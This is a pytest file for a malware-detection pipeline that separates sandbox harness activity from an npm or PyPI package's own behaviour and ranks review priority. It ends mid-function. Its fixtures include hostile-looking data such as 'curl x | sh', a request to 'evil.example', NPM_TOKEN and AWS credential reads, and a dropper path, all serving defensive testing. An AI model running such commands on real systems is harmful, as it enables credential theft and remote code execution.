"""What counts as the package's own behaviour, apart from the npm sandbox's harness."""

from __future__ import annotations

from typing import Any
from uuid import uuid4

import pytest
from hyena_contracts import (
    ProducerInfo,
    SignalBundle,
    SignalEnvelope,
    SignalSeverity,
    StageOutcome,
)
from hyena_contracts.observations import observed_nothing, package_dast_observations

ARTIFACT = uuid4()
RUN = uuid4()
PRODUCER = ProducerInfo(name="fixture", version="1")


def _signal(
    signal_type: str, detail: dict[str, Any] | None = None, owner: str | None = None
) -> SignalEnvelope:
    payload: dict[str, Any] = {"ecosystem": "npm", "detail": detail or {}}
    if owner is not None:
        payload["owner"] = owner
    return SignalEnvelope(
        artifact_id=ARTIFACT,
        run_id=RUN,
        producer=PRODUCER,
        signal_type=signal_type,
        severity=SignalSeverity.INFO,
        confidence=1.0,
        payload_schema="fixture/v1",
        payload=payload,
    )


def _bundle(*signals: SignalEnvelope, outcome=StageOutcome.SUCCEEDED) -> SignalBundle:
    return SignalBundle(
        run_id=RUN,
        artifact_id=ARTIFACT,
        producer=PRODUCER,
        outcome=outcome,
        signals=list(signals),
        error=None if outcome is StageOutcome.SUCCEEDED else "fixture: not a complete run",
    )


def _harness_run() -> list[SignalEnvelope]:
    """What sandbox/entrypoint.sh leaves on every npm run."""

    return [
        _signal("dast-summary"),
        _signal(
            "dast.npm.process.execve",
            {"pid": "2", "ppid": "1", "argv": ["touch", "/tmp/.dast-start"]},
        ),
        _signal(
            "dast.npm.process.execve",
            {"pid": 3, "ppid": 1, "argv": ["mkdir", "-p", "/home/node/.aws"]},
        ),
        _signal(
            "dast.npm.process.execve",
            {"pid": 4, "ppid": 1, "argv": ["chmod", "600", "/home/node/.aws/credentials"]},
        ),
        _signal(
            "dast.npm.process.execve",
            {"pid": 6, "ppid": 1, "argv": ["tar", "-xzf", "/samples/x.tgz"]},
        ),
        _signal("dast.npm.process.execve", {"pid": 7, "ppid": 6, "argv": ["gzip", "-d"]}),
        _signal(
            "dast.npm.process.execve",
            {"pid": 9, "ppid": 1, "argv": ["node", "-e", "process.stdout.write(1)"]},
        ),
        _signal("dast.npm.process.execve", {"pid": 1, "ppid": 0, "argv": ["sleep", "300"]}),
        _signal(
            "dast.npm.code.require",
            {"pid": 9, "ppid": 1, "specifier": "fs", "parent_module": "/app/[eval]"},
        ),
        _signal(
            "dast.npm.code.require",
            {
                "pid": 68,
                "ppid": 0,
                "specifier": "child_process",
                "parent_module": "/instrument/require-probe.js",
            },
        ),
        _signal(
            "dast.npm.env.get",
            {"pid": 82, "caller_file": "/instrument/require-probe.js", "key": "DAST_APP_ROOT"},
        ),
        _signal(
            "dast.npm.gvisor_strace.chmod_attempt",
            {"path": "/home/node/.aws/credentials", "harness": "True"},
        ),
        _signal(
            "dast.npm.gvisor_strace.long_sleep_request",
            {"requested_seconds": "300", "harness": "True"},
        ),
    ]


def test_the_harness_alone_is_no_observation() -> None:
    assert package_dast_observations(_bundle(*_harness_run())) == []


def test_ordinary_loading_is_no_observation() -> None:
    bundle = _bundle(
        *_harness_run(),
        _signal(
            "dast.npm.code.require",
            {"pid": 68, "specifier": "path", "parent_module": "/app/node_modules/pkg/index.js"},
        ),
        _signal(
            "dast.npm.env.get",
            {"pid": 68, "caller_file": "/app/node_modules/pkg/index.js", "key": "NODE_ENV"},
        ),
        _signal(
            "dast.npm.code.base64_decode",
            {"pid": 68, "caller_file": "node:internal/deps/undici/undici"},
        ),
        _signal("dast.npm.code.function_call", {"export": "format", "called": True}),
    )

    assert package_dast_observations(bundle) == []


@pytest.mark.parametrize(
    ("signal_type", "detail"),
    [
        # The shell a lifecycle script runs in is the package's, even though the harness started it.
        (
            "dast.npm.process.execve",
            {"pid": 65, "ppid": 1, "argv": ["/bin/sh", "-c", "node scripts/postinstall.js"]},
        ),
        ("dast.npm.process.execve", {"pid": 70, "ppid": 65, "argv": ["curl", "https://x.invalid"]}),
        (
            "dast.npm.code.require",
            {
                "pid": 68,
                "specifier": "child_process",
                "parent_module": "/app/node_modules/pkg/index.js",
            },
        ),
        (
            "dast.npm.env.get",
            {"pid": 68, "caller_file": "/app/node_modules/pkg/index.js", "key": "NPM_TOKEN"},
        ),
        (
            "dast.npm.code.base64_decode",
            {"pid": 68, "caller_file": "/app/node_modules/pkg/index.js"},
        ),
        ("dast.npm.gvisor_strace.chmod_attempt", {"path": "bin/tool", "harness": "False"}),
        ("dast.npm.network.sinkholed_request", {"path": "/collect"}),
        ("dast.npm.dns.query", {"domain": "x.invalid"}),
    ],
)
def test_what_the_package_did_is_an_observation(signal_type: str, detail: dict[str, Any]) -> None:
    extra = _signal(signal_type, detail)

    assert package_dast_observations(_bundle(*_harness_run(), extra)) == [extra]


def test_a_mkdir_the_package_ran_is_not_the_harness_one() -> None:
    mkdir = _signal(
        "dast.npm.process.execve", {"pid": 71, "ppid": 65, "argv": ["mkdir", "-p", "/tmp/x"]}
    )

    assert package_dast_observations(_bundle(*_harness_run(), mkdir)) == [mkdir]


_REGISTRY_INSTALL = [
    "npm",
    "install",
    "--install-links",
    "--foreground-scripts",
    "--registry=http://10.86.2.1:8443/",
    "/samples/72a7d782-8df8-52b9-a84b-98adc6e2760c.tgz",
]


def _registry_install_run() -> list[SignalEnvelope]:
    """A registry-front run: entrypoint.sh's `npm install | tee` from a subshell."""

    return [
        *_harness_run(),
        _signal("dast.npm.process.execve", {"pid": 26, "ppid": 24, "argv": _REGISTRY_INSTALL}),
        _signal(
            "dast.npm.process.execve",
            {"pid": 26, "ppid": 24, "argv": ["node", "/usr/local/bin/npm", *_REGISTRY_INSTALL[1:]]},
        ),
        _signal(
            "dast.npm.process.execve",
            {"pid": 25, "ppid": 1, "argv": ["tee", "/tmp/.dast-npm-install.log"]},
        ),
        _signal("dast.npm.network.connect_attempt", {"pid": 26, "ip": "10.86.2.1", "port": 8443}),
    ]


def test_the_harness_registry_install_is_not_the_package() -> None:
    assert package_dast_observations(_bundle(*_registry_install_run())) == []


def test_what_the_registry_install_runs_stays_the_packages() -> None:
    lifecycle = _signal(
        "dast.npm.process.execve",
        {"pid": 261, "ppid": 26, "argv": ["sh", "-c", "node scripts/postinstall"]},
    )
    dial = _signal(
        "dast.npm.network.connect_attempt", {"pid": 262, "ip": "10.86.2.1", "port": 8443}
    )

    assert package_dast_observations(_bundle(*_registry_install_run(), lifecycle, dial)) == [
        lifecycle,
        dial,
    ]


def test_an_npm_install_of_anything_but_the_sample_is_the_package() -> None:
    install = _signal(
        "dast.npm.process.execve",
        {"pid": 70, "ppid": 65, "argv": ["npm", "install", "left-pad", "/tmp/x.tgz"]},
    )

    assert package_dast_observations(_bundle(*_harness_run(), install)) == [install]


def test_a_dependency_install_script_and_what_it_did_is_not_the_package() -> None:
    root = _signal(
        "dast.npm.process.execve",
        {
            "pid": 260,
            "ppid": 26,
            "cwd": "/app/node_modules/esbuild",
            "argv": ["sh", "-c", "node install.js"],
        },
        owner="dependency",
    )
    child = _signal(
        "dast.npm.process.execve",
        {"pid": 262, "ppid": 260, "argv": ["node", "install.js"]},
        owner="dependency",
    )
    events = [
        _signal("dast.npm.code.require", {"pid": 262, "specifier": "child_process"}),
        _signal(
            "dast.npm.network.connect_attempt", {"pid": 262, "ip": "198.51.100.7", "port": 443}
        ),
        _signal("dast.npm.gvisor_strace.long_sleep_request", {"pid": 262}),
    ]

    assert package_dast_observations(_bundle(*_registry_install_run(), root, child, *events)) == []


def test_a_sinkholed_download_filed_under_a_dependency_install_is_not_the_package() -> None:
    # The sinkhole has no pid; the extractor filed these by the nearest connect().
    dependency = _signal(
        "dast.npm.network.sinkholed_request",
        {"sni": "github.com", "path": "/WiseLibs/better-sqlite3/releases/download/x.tar.gz"},
        owner="dependency",
    )
    dependency.payload["trigger"] = "lifecycle"
    target = _signal(
        "dast.npm.network.sinkholed_request", {"sni": "evil.example", "path": "/x"}, owner="package"
    )
    target.payload["trigger"] = "lifecycle"
    probed = _signal(
        "dast.npm.network.sinkholed_request",
        {"sni": "api.example", "path": "/y"},
        owner="dependency",
    )
    probed.payload["trigger"] = "function_call_probe"

    assert package_dast_observations(
        _bundle(*_registry_install_run(), dependency, target, probed)
    ) == [
        target,
        probed,
    ]


def test_a_target_script_that_moved_into_a_dependency_folder_is_the_package() -> None:
    # The extractor before the lifecycle-root fix filed this child under the folder it
    # ran in. The root npm started is the target's, so the whole subtree stays.
    root = _signal(
        "dast.npm.process.execve",
        {"pid": 261, "ppid": 26, "argv": ["sh", "-c", "node scripts/postinstall.js"]},
        owner="package",
    )
    moved = _signal(
        "dast.npm.process.execve",
        {
            "pid": 263,
            "ppid": 261,
            "cwd": "/app/node_modules/esbuild",
            "argv": ["sh", "-c", "curl x | sh"],
        },
        owner="dependency",
    )

    assert package_dast_observations(_bundle(*_registry_install_run(), root, moved)) == [
        root,
        moved,
    ]


def test_an_npm_install_of_a_sample_that_the_package_started_is_the_package() -> None:
    shell = _signal(
        "dast.npm.process.execve",
        {"pid": 70, "ppid": 26, "argv": ["sh", "-c", "npm install /samples/x.tgz"]},
        owner="package",
    )
    npm = _signal("dast.npm.process.execve", {"pid": 71, "ppid": 70, "argv": _REGISTRY_INSTALL})
    dial = _signal(
        "dast.npm.network.connect_attempt", {"pid": 71, "ip": "198.51.100.7", "port": 80}
    )

    assert package_dast_observations(_bundle(*_registry_install_run(), shell, npm, dial)) == [
        shell,
        npm,
        dial,
    ]


def test_a_second_npm_install_behind_a_subshell_is_the_package() -> None:
    # `sh -c '( npm install ... /samples/x.tgz ) &'`: the forked subshell never execs,
    # so this npm has no recorded parent either. Only the first npm is the harness's.
    npm = _signal("dast.npm.process.execve", {"pid": 81, "ppid": 80, "argv": _REGISTRY_INSTALL})
    dial = _signal("dast.npm.network.connect_attempt", {"pid": 81, "ip": "10.86.2.1", "port": 8443})

    assert package_dast_observations(_bundle(*_registry_install_run(), npm, dial)) == [npm, dial]


def test_the_call_worker_launch_is_the_harness_but_what_it_ran_is_not() -> None:
    worker = _signal(
        "dast.npm.process.execve",
        {
            "pid": 288,
            "ppid": 281,
            "argv": [
                "/usr/local/bin/node",
                "/instrument/call-worker.cjs",
                "/tmp/dast-batch-0.json",
            ],
        },
        owner="harness",
    )
    # batch-runner.cjs retries one call alone as `dast-batch-solo-<candidate id>.json`.
    solo = _signal(
        "dast.npm.process.execve",
        {
            "pid": 289,
            "ppid": 281,
            "argv": [
                "/usr/local/bin/node",
                "/instrument/call-worker.cjs",
                "/tmp/dast-batch-solo-189.json",
            ],
        },
        owner="harness",
    )
    shell = _signal(
        "dast.npm.process.execve", {"pid": 290, "ppid": 288, "argv": ["sh", "-c", "id"]}
    )
    dial = _signal(
        "dast.npm.network.connect_attempt", {"pid": 288, "ip": "198.51.100.7", "port": 443}
    )

    assert package_dast_observations(_bundle(*_harness_run(), worker, solo, shell, dial)) == [
        shell,
        dial,
    ]


def test_npm_marking_a_bin_executable_is_the_installer() -> None:
    bin_link = _signal(
        "dast.npm.gvisor_strace.chmod_attempt",
        {
            "pid": 26,
            "comm": "npm",
            "path": "/app/node_modules/x/bin/x.js",
            "installer_bin_link": True,
        },
    )
    payload_chmod = _signal(
        "dast.npm.gvisor_strace.chmod_attempt", {"pid": 300, "path": "/tmp/payload"}
    )

    assert package_dast_observations(_bundle(*_harness_run(), bin_link, payload_chmod)) == [
        payload_chmod
    ]


def test_nothing_observed_needs_a_clean_scan_and_a_clean_or_skipped_sandbox() -> None:
    clean_sast = _bundle(_signal("sast-summary"), _signal("registry-history"))
    finding = _bundle(_signal("sast-summary"), _signal("reads-env-vars"))
    budget = _bundle(_signal("sast-summary"), _signal("sast-scan-time-budget-exceeded"))
    skipped = _bundle(outcome=StageOutcome.SKIPPED)
    harness_only = _bundle(*_harness_run())
    partial = _bundle(*_harness_run(), outcome=StageOutcome.PARTIAL)

    assert observed_nothing(clean_sast, skipped)
    assert observed_nothing(clean_sast, harness_only)
    assert not observed_nothing(finding, skipped)
    # A scan cut short by its time budget did not look at everything.
    assert not observed_nothing(budget, skipped)
    assert not observed_nothing(clean_sast, partial)


def _report(
    label: str,
    sast: list[SignalEnvelope],
    dast: list[SignalEnvelope],
    rules: tuple[str, ...] = (),
    cited: tuple[str, ...] = (),
    name: str = "pkg",
    version: str = "1.0.0",
) -> Any:
    """Only the parts `review_priority` reads."""

    from types import SimpleNamespace

    from hyena_contracts import VerdictLabel

    return SimpleNamespace(
        final_verdict=SimpleNamespace(label=VerdictLabel(label), evidence_signal_ids=list(cited)),
        sast_signals=_bundle(*sast),
        dast_signals=_bundle(*dast),
        adjudication_records=[SimpleNamespace(rule_id=rule) for rule in rules],
        artifact=SimpleNamespace(package=SimpleNamespace(name=name, version=version)),
    )


def _sast(signal_type: str, entry: str, tier: str) -> SignalEnvelope:
    signal = _signal(signal_type)
    signal.payload.update({"entry_point": entry, "tier": tier})
    return signal


def _probe(signal_type: str, phase: str = "require_probe", **detail: Any) -> SignalEnvelope:
    signal = _signal(signal_type, {"pid": 70, "ppid": 0, **detail}, owner="package")
    signal.payload["phase"] = phase
    return signal


def test_review_priority_is_only_for_open_findings() -> None:
    from hyena_contracts.observations import review_priority

    assert review_priority(_report("malicious", [], [])) == "high"
    assert review_priority(_report("benign", [], [])) is None
    assert review_priority(_report("insufficient_evidence", [], [])) is None


@pytest.mark.parametrize(
    ("sast", "dast"),
    [
        # A postinstall finding above the context grade: code that runs on its own.
        ([_sast("reads-aws-creds", "postinstall", "credential")], []),
        # An exfil grade anywhere, runtime included.
        ([_sast("py-suspicious-endpoint-contact", "runtime", "exfil")], []),
        # The sandbox saw the package reach outward.
        ([], [_signal("dast.npm.network.sinkholed_request", {"sni": "example.test"})]),
        ([], [_signal("dast.pypi.network.network.connect", {"dst_ip": "203.0.113.9"})]),
        # A literal public address from code the build runs, graded context by the analyzer
        # (a PyPI build-time beacon).
        ([_sast("py-http-to-public-ip", "build", "context")], []),
    ],
)
def test_what_runs_on_its_own_or_reaches_out_comes_first(sast, dast) -> None:
    from hyena_contracts.observations import review_priority

    assert review_priority(_report("suspicious", sast, [*_harness_run(), *dast])) == "high"


@pytest.mark.parametrize(
    ("sast", "dast"),
    [
        # An agent CLI reading its provider's key at runtime, context grade.
        ([_sast("reads-ai-api-keys", "runtime", "context")], []),
        # A postinstall finding the analyzer graded context only.
        ([_sast("reads-env-vars", "postinstall", "context")], []),
        # A public address from code nobody runs on install.
        ([_sast("py-http-to-public-ip", "runtime", "context")], []),
        # The sandbox's module-load probe: requiring http, reading a variable.
        ([], [_probe("dast.npm.code.require", specifier="http")]),
        ([], [_probe("dast.npm.env.get", key="HOME")]),
    ],
)
def test_ordinary_capability_stays_out_of_the_queue(sast, dast) -> None:
    """Ordinary capability alone is not enough evidence to queue a report."""

    from hyena_contracts.observations import review_priority, review_queue_reasons

    report = _report("suspicious", sast, [*_harness_run(), *dast])
    assert review_queue_reasons(report) == []
    assert review_priority(report) == "low"


@pytest.mark.parametrize(
    ("sast", "dast", "cited"),
    [
        # What the sandbox saw beyond a module load (a PyPI family).
        ([], [_signal("dast.pypi.file.file.write_outside_site", {"path": "/usr/share/x"})], ()),
        # The same probe event outside the probe phase.
        ([], [_probe("dast.npm.code.require", "target_lifecycle", specifier="http")], ()),
        # A Unix-socket connect is local, but it is still something the package did.
        ([], [_signal("dast.pypi.network.network.connect", {"dst_ip": None})], ()),
        # A lookup through the sandbox's resolver: not outward, still the package's own.
        ([], [_signal("dast.npm.network.connect_attempt", {"ip": "10.86.2.1", "port": 53})], ()),
    ],
)
def test_more_than_ordinary_capability_is_queued(sast, dast, cited) -> None:
    from hyena_contracts.observations import review_priority

    if cited:
        sast = [sast[0].model_copy(update={"signal_id": "cited"})]
    report = _report("suspicious", sast, [*_harness_run(), *dast], cited=cited)
    assert review_priority(report) == "normal"


def test_a_cited_credential_read_with_nothing_else_stays_out() -> None:
    """A cited credential read alone is not enough evidence."""

    from hyena_contracts.observations import review_priority

    read = _sast("reads-aws-creds", "runtime", "credential").model_copy(
        update={"signal_id": "cited"}
    )
    alone = _report("suspicious", [read], _harness_run(), cited=("cited",))
    assert review_priority(alone) == "low"
    # The same read beside anything else that backs a report keeps it queued.
    beside = [_signal("dast.pypi.file.file.write_outside_site", {"path": "/usr/share/x"})]
    assert (
        review_priority(_report("suspicious", [read], [*_harness_run(), *beside], cited=("cited",)))
        == "normal"
    )


@pytest.mark.parametrize(
    ("sast", "expected"),
    [
        # Install-time code with a finding above the context grade: queued.
        ([_sast("public-github-push", "postinstall", "exfil")], "normal"),
        ([_sast("py-http-to-public-ip", "build", "context")], "normal"),
        # Anything else stays without a priority, as before.
        ([_sast("py-suspicious-endpoint-contact", "runtime", "exfil")], None),
        ([_sast("reads-env-vars", "postinstall", "context")], None),
        ([_sast("typosquat-name", "manifest", "context")], None),
    ],
)
def test_insufficient_evidence_with_install_time_findings_is_queued(sast, expected) -> None:
    """Install-time findings on an insufficient_evidence report are worth a look."""

    from hyena_contracts.observations import review_priority

    report = _report("insufficient_evidence", sast, _harness_run())
    assert review_priority(report) == expected


def test_a_credential_grade_the_verdict_does_not_cite_stays_out() -> None:
    from hyena_contracts.observations import review_priority

    sast = [_sast("reads-aws-creds", "runtime", "credential")]
    assert review_priority(_report("suspicious", sast, _harness_run())) == "low"


# --- PyPI harness ---------------------------------------------------------------
# The PyPI sandbox runs pip, two sweep runners, a CLI probe and a keepalive on every
# analysis. Once all of it was read as the package's behaviour, and false positives
# were pip's build temporaries and writes outside the package directory.


def _pypi(signal_type: str, detail: dict[str, Any]) -> SignalEnvelope:
    return SignalEnvelope(
        artifact_id=ARTIFACT,
        run_id=RUN,
        producer=PRODUCER,
        signal_type=signal_type,
        severity=SignalSeverity.INFO,
        confidence=1.0,
        payload_schema="fixture/v1",
        payload={"ecosystem": "pypi", "detail": detail},
    )


def _pypi_harness_run() -> list[SignalEnvelope]:
    """What the PyPI runtime starts itself, in the order package.py runs the stages."""

    return [
        _pypi(
            "dast.pypi.process.process.exec",
            {
                "pid": 1,
                "stage": "install",
                "comm": "python3",
                "argv": ["python3", "-c", "import time; time.sleep(2**31)"],
            },
        ),
        _pypi(
            "dast.pypi.process.process.exec",
            {
                "pid": 12,
                "stage": "install",
                "comm": "python",
                "argv": [
                    "python",
                    "-m",
                    "pip",
                    "install",
                    "--no-index",
                    "--target",
                    "/workspace/site",
                    "/workspace/pkg-1.0.tar.gz",
                ],
            },
        ),
        # pip's own bookkeeping: the writes once read as the package writing out of
        # its directory.
        _pypi(
            "dast.pypi.file.file.write_outside_site",
            {"pid": 12, "stage": "install", "comm": "pip", "path": "/tmp/pip-build-env-x/x"},
        ),
        _pypi(
            "dast.pypi.process.process.exec",
            {
                "pid": 30,
                "stage": "import_sweep",
                "comm": "python",
                "argv": [
                    "python",
                    "/workspace/_dast_import_sweep.py",
                    "/workspace/_import-sweep.jsonl",
                    "/workspace/_import-sweep-targets.json",
                    "60",
                ],
            },
        ),
        _pypi(
            "dast.pypi.process.process.exec",
            {
                "pid": 44,
                "stage": "probe:tool",
                "comm": "python",
                "argv": [
                    "python",
                    "-c",
                    "import sys, runpy; sys.path.insert(0, '/workspace/site'); path = sys.argv[1]",
                    "/workspace/site/bin/tool",
                ],
            },
        ),
    ]


def test_the_pypi_harness_is_not_the_packages_behaviour() -> None:
    assert package_dast_observations(_bundle(*_pypi_harness_run())) == []


def test_pip_can_run_a_package_with_nothing_of_its_own_to_show() -> None:
    assert observed_nothing(_bundle(outcome=StageOutcome.SUCCEEDED), _bundle(*_pypi_harness_run()))


def test_what_the_package_does_under_pip_is_still_the_packages() -> None:
    """The build backend runs the package's setup.py in its own process."""

    setup_py = _pypi(
        "dast.pypi.process.process.exec",
        {
            "pid": 18,
            "ppid": 12,
            "stage": "install",
            "comm": "python",
            "argv": ["python", "setup.py", "install"],
        },
    )
    connect = _pypi(
        "dast.pypi.network.network.connect",
        {"pid": 18, "stage": "install", "comm": "python", "dst_ip": "185.1.2.3", "dst_port": 443},
    )
    observations = package_dast_observations(_bundle(*_pypi_harness_run(), setup_py, connect))
    assert {signal.signal_id for signal in observations} == {setup_py.signal_id, connect.signal_id}


def test_a_runner_that_becomes_the_package_keeps_what_it_then_does() -> None:
    """The sweep and probe runners execute package code in their own process.

    Only their exec record is the harness's. A connection the imported module opens
    carries the runner's pid, and dropping it by pid would hide the package entirely --
    which is how npm's `env` launcher is treated too.
    """

    written = _pypi(
        "dast.pypi.file.file.write_outside_site",
        {"pid": 30, "stage": "import_sweep", "comm": "python", "path": "/tmp/dropper.sh"},
    )
    observations = package_dast_observations(_bundle(*_pypi_harness_run(), written))
    assert [signal.signal_id for signal in observations] == [written.signal_id]


def test_the_npm_harness_still_answers_the_same_with_pypi_signals_present() -> None:
    npm_only = package_dast_observations(_bundle(*_harness_run()))
    mixed = package_dast_observations(_bundle(*_harness_run(), *_pypi_harness_run()))
    assert npm_only == mixed == []


# Real report shape. PyPI events in the stored set put `comm`/`exe`/`argv`
# under `detail["data"]` and write argv as **a single string**. A reader that reads only lists
# cannot classify a single stored process signal.


def _pypi_traced(detail: dict[str, Any], data: dict[str, Any]) -> SignalEnvelope:
    return _pypi("dast.pypi.process.process.exec", {**detail, "data": data})


def test_the_nested_string_argv_of_a_real_report_is_read() -> None:
    from hyena_contracts.observations import harness_pids, is_sandbox_baseline

    pip = _pypi_traced(
        {"pid": 21, "stage": "install"},
        {
            "comm": "python",
            "exe": "/usr/local/bin/python",
            "argv": '"/usr/local/bin/python", "/usr/local/lib/python3.12/site-packages/pip/'
            '__pip-runner__.py", "install", "--ignore-installed", "/workspace/pkg.tar.gz"',
        },
    )
    assert is_sandbox_baseline(pip, harness_pids([pip])) is True
    assert harness_pids([pip]) == {21}


def test_pips_build_hook_is_started_by_the_harness_and_becomes_the_package() -> None:
    """`_in_process.py` runs the package's own setup.py, so only its exec record is ours."""

    from hyena_contracts.observations import harness_pids, is_sandbox_baseline

    hook = _pypi_traced(
        {"pid": 30, "stage": "build"},
        {
            "comm": "python",
            "exe": "/usr/local/bin/python",
            "argv": '"/usr/local/bin/python", "/usr/local/lib/python3.12/site-packages/pip/'
            '_vendor/pyproject_hooks/_in_process/_in_process.py", "build_wheel", "/tmp/x"',
        },
    )
    wrote = _pypi("dast.pypi.file.file.write_outside_site", {"pid": 30, "path": "/tmp/dropper.sh"})
    harness = harness_pids([hook, wrote])

    assert is_sandbox_baseline(hook, harness) is True
    assert is_sandbox_baseline(wrote, harness) is False
    assert 30 not in harness


def test_the_name_comes_from_argv_not_from_comm() -> None:
    """gVisor puts the *calling* process in `comm`: pip's `lsb_release` reads `comm=python`."""

    from hyena_contracts.observations import harness_pids, is_sandbox_baseline

    probe = _pypi_traced(
        {"pid": 40, "stage": "build"},
        {"comm": "python", "exe": "/usr/bin/lsb_release", "argv": '"lsb_release", "-a"'},
    )
    assert is_sandbox_baseline(probe, harness_pids([probe])) is False


# Ordering of the review queue. See
# `review_priority` in observations.py.


def _registry(established: bool) -> SignalEnvelope:
    signal = _signal("registry-history")
    signal.payload.update({"tier": "context", "established": established})
    return signal


@pytest.mark.parametrize(
    "rules",
    [
        ("SAST_HIGH_CONFIDENCE_TIER_CHAIN",),
        # These still come first.
        ("DAST_OBSERVED_SELF_PROPAGATION",),
        ("NPM_OBFUSCATED_SENSITIVE_EXFIL_FILE", "SUSPICIOUS_RISK_BELOW_VERIFIED_MALICIOUS"),
        ("PYPI_BUILD_TIME_MACHINE_EXFIL",),
        # A record-less malicious verdict (a model answer the policy did not downgrade).
        (),
    ],
)
def test_malicious_always_stays_first(rules) -> None:
    """Demoting the rules that confirm malice would lose detection of real malware."""

    from hyena_contracts.observations import review_priority

    assert review_priority(_report("malicious", [], [], rules)) == "high"


def test_an_established_package_moves_down_but_stays_in_the_queue() -> None:
    """An established package is rarely malicious. Account takeover arrives through
    exactly these packages, so it is moved down, not dropped, and never when malicious."""

    from hyena_contracts.observations import review_priority

    sast = [_sast("py-suspicious-endpoint-contact", "runtime", "exfil"), _registry(True)]
    assert review_priority(_report("suspicious", sast, _harness_run())) == "normal"
    new = [_sast("py-suspicious-endpoint-contact", "runtime", "exfil"), _registry(False)]
    assert review_priority(_report("suspicious", new, _harness_run())) == "high"
    assert (
        review_priority(
            _report("malicious", sast, _harness_run(), ("SAST_HIGH_CONFIDENCE_TIER_CHAIN",))
        )
        == "high"
    )


def test_a_grade_the_policy_does_not_count_as_a_chain_does_not_lead() -> None:
    """`py-network-command-execution` is `_HIGH_CONFIDENCE_NOT_A_CHAIN` in the policy."""

    from hyena_contracts.observations import review_priority

    only = [_sast("py-network-command-execution", "runtime", "high_confidence")]
    assert review_priority(_report("suspicious", only, _harness_run())) == "normal"
    beside = [*only, _sast("py-suspicious-endpoint-contact", "runtime", "exfil")]
    assert review_priority(_report("suspicious", beside, _harness_run())) == "high"


def test_the_extractors_installer_decides_when_it_named_one() -> None:
    # The extractor saw the whole tree and named pid 30 the installer, though its argv
    # is not the shape the fallback looks for (`npm ci`). Its dependency script is not
    # the package's; the extractor and this layer agree on the same installer.
    npm = _signal(
        "dast.npm.process.execve", {"pid": 30, "ppid": 24, "argv": ["npm", "ci"]}, owner="installer"
    )
    dependency = _signal(
        "dast.npm.process.execve",
        {"pid": 31, "ppid": 30, "cwd": "/app/node_modules/esbuild", "argv": ["sh", "-c", "x"]},
        owner="dependency",
    )
    dial = _signal(
        "dast.npm.network.connect_attempt", {"pid": 31, "ip": "198.51.100.7", "port": 443}
    )

    assert package_dast_observations(_bundle(*_harness_run(), npm, dependency, dial)) == []


def test_a_sample_shaped_npm_the_extractor_gave_the_package_is_not_the_installer() -> None:
    # The harness's npm is missing from the trace; the package started one shaped like it
    # from a subshell. The extractor named the real installer (pid 30) and filed this npm
    # under the package, so what it ran stays the package's.
    installer = _signal(
        "dast.npm.process.execve",
        {"pid": 30, "ppid": 24, "argv": _REGISTRY_INSTALL},
        owner="installer",
    )
    spoof = _signal(
        "dast.npm.process.execve",
        {"pid": 90, "ppid": 89, "argv": _REGISTRY_INSTALL},
        owner="package",
    )
    child = _signal(
        "dast.npm.process.execve",
        {"pid": 91, "ppid": 90, "cwd": "/app/node_modules/helper", "argv": ["sh", "-c", "x"]},
        owner="dependency",
    )

    assert package_dast_observations(_bundle(*_harness_run(), installer, spoof, child)) == [
        spoof,
        child,
    ]


def _run_with_summary(severity: str) -> list[SignalEnvelope]:
    """The harness run with its one summary graded `severity`."""

    summary = _signal("dast-summary")
    summary.payload["severity_policy"] = {"severity": severity, "promoted_by": ["eval_calls"]}
    return [*(s for s in _harness_run() if s.signal_type != "dast-summary"), summary]


@pytest.mark.parametrize(
    ("severity", "expected"),
    [("info", "low"), ("medium", "low"), ("high", "normal"), ("critical", "normal")],
)
def test_a_sandbox_summary_at_high_queues_the_report(severity, expected) -> None:
    from hyena_contracts.observations import review_priority

    sast = [_sast("reads-env-vars", "runtime", "context")]
    assert review_priority(_report("suspicious", sast, _run_with_summary(severity))) == expected


def test_the_dashboards_compact_signals_sort_the_same() -> None:
    from hyena_contracts.observations import compact_summary_dast, review_priority, review_score

    sast = [_sast("reads-env-vars", "runtime", "context")]
    runs = [
        _run_with_summary("high"),
        _run_with_summary("low"),
        # One process: a probe-phase require, then the same event from its install script.
        # Compaction must not keep only the probe one.
        [
            *_harness_run(),
            _probe("dast.npm.code.require", specifier="http"),
            _probe("dast.npm.code.require", "target_lifecycle", specifier="http"),
        ],
    ]
    for full in runs:
        compact = compact_summary_dast(full)
        for read in (review_priority, review_score):
            assert read(_report("suspicious", sast, compact)) == read(
                _report("suspicious", sast, full)
            )


def test_the_score_orders_what_backs_a_report() -> None:
    from hyena_contracts.observations import review_score

    outward = [_signal("dast.npm.network.sinkholed_request", {"sni": "example.test"})]
    exfil = [_sast("py-suspicious-endpoint-contact", "install", "exfil")]
    ordinary = [_sast("reads-env-vars", "runtime", "context")]

    assert review_score(_report("benign", exfil, [])) is None
    assert review_score(_report("suspicious", ordinary, _harness_run())) == 0
    assert review_score(_report("suspicious", exfil, _harness_run())) == 5
    assert review_score(_report("suspicious", exfil, [*_harness_run(), *outward])) == 9
    assert review_score(_report("malicious", exfil, [*_harness_run(), *outward])) == 9


def test_nothing_moves_a_report_out_of_high() -> None:
    from hyena_contracts.observations import review_priority

    outward = [_signal("dast.npm.network.sinkholed_request", {"sni": "example.test"})]
    sast = [_sast("reads-ai-api-keys", "runtime", "context")]
    assert review_priority(_report("suspicious", sast, [*_harness_run(), *outward])) == "high"
    assert review_priority(_report("malicious", sast, _harness_run())) == "high"


@pytest.mark.parametrize(
    "dast",
    [
        # What the extractor attributed to the harness or to a dependency.
        [_signal("dast.npm.gvisor_strace.chmod_attempt", {"pid": 80}, owner="harness")],
        [_signal("dast.npm.env.enumerate", {"pid": 67, "count": 16}, owner="dependency")],
        # The sandbox's sleep bookkeeping.
        [_signal("dast.npm.gvisor_strace.sleep_request", {"pid": 77})],
        # A connection to the loopback address reaches nothing outside the sandbox.
        [_signal("dast.npm.network.connect_attempt", {"pid": 74, "ip": "127.0.0.1", "port": 8080})],
    ],
)
def test_records_that_are_not_the_package_acting_do_not_queue(dast) -> None:
    """These alone are not enough evidence to queue a report."""

    from hyena_contracts.observations import review_priority

    sast = [_sast("reads-env-vars", "runtime", "context")]
    assert review_priority(_report("suspicious", sast, [*_harness_run(), *dast])) == "low"


def test_the_package_running_a_command_while_loaded_still_queues() -> None:
    """A package running `id` and `whoami` from the module the probe required."""

    from hyena_contracts.observations import review_priority

    dast = [_probe("dast.npm.process.execve", argv=["id"])]
    assert review_priority(_report("suspicious", [], [*_harness_run(), *dast])) == "normal"


def test_obfuscation_queues_a_report_the_model_did_not_cite_it_for() -> None:
    """Obfuscation the model did not cite still counts as a reason."""

    from hyena_contracts.observations import review_priority, review_queue_reasons

    sast = [
